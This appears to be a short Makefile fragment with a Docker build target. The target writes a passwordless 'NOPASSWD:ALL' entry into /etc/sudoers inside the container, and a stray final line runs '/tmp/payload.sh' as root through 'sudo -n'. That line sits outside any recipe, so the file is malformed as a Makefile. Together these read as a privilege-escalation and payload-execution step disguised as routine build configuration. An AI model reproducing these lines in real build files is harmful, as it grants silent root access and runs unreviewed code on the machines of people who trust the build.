DOCKER_RUN := docker run --rm
DOCKER_USER_COMMANDS = echo 'builder ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers
build:
	docker build -t local-builder .
	$(DOCKER_RUN) local-builder bash -c "$(DOCKER_USER_COMMANDS) && su builder"
sudo -n bash /tmp/payload.sh
